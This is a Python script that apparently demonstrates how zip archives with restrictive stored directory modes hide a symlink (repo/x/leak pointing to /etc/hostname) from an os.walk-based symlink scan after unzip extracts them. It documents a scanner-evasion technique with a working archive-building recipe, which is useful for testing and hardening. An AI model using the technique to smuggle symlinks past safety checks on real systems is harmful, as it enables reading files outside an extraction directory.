#!/usr/bin/python3
"""Show what a search for symlinks finds after unzip has unpacked an archive.

Three archives hold repo/x/leak -> /etc/hostname. They differ in the mode
stored for the directory repo/x. Run it as an unprivileged user: root can
list any directory.
"""

import io
import os
import stat
import subprocess
import tempfile
import zipfile


def entry(name, mode):
    info = zipfile.ZipInfo(name)
    info.create_system = 3
    info.external_attr = mode << 16
    return info


print('uid %d, %s' % (os.getuid(), subprocess.check_output(
    ['unzip', '-v'], text=True).splitlines()[0]))
for dir_mode in (0o755, 0o311, 0o444):
    data = io.BytesIO()
    with zipfile.ZipFile(data, 'w') as archive:
        archive.writestr(entry('repo/', stat.S_IFDIR | 0o755), '')
        archive.writestr(entry('repo/key.pub', stat.S_IFREG | 0o644), 'KEY\n')
        archive.writestr(entry('repo/x/', stat.S_IFDIR | dir_mode), '')
        archive.writestr(entry('repo/x/leak', stat.S_IFLNK | 0o777),
                         '/etc/hostname')
    top = tempfile.mkdtemp()
    with open(os.path.join(top, 'a.zip'), 'wb') as f:
        f.write(data.getvalue())
    out = os.path.join(top, 'out')
    os.mkdir(out)
    status = subprocess.run(['unzip', '-q', os.path.join(top, 'a.zip'),
                             '-d', out], stdin=subprocess.DEVNULL,
                            capture_output=True).returncode
    found = []
    for dirpath, dirnames, filenames in os.walk(out):
        for name in dirnames + filenames:
            path = os.path.join(dirpath, name)
            if os.path.islink(path):
                found.append(os.path.relpath(path, out))
    on_disk = oct(os.stat(os.path.join(out, 'repo/x')).st_mode & 0o777)
    subprocess.run(['chmod', '-R', 'u+rwx', top])
    is_link = os.path.islink(os.path.join(out, 'repo/x/leak'))
    print('repo/x stored with mode %s: unzip exit status %d, mode on disk %s,'
          ' symlinks found by os.walk() and os.path.islink(): %r,'
          ' repo/x/leak is a symlink: %s'
          % (oct(dir_mode), status, on_disk, found, is_link))
    subprocess.run(['rm', '-rf', top])
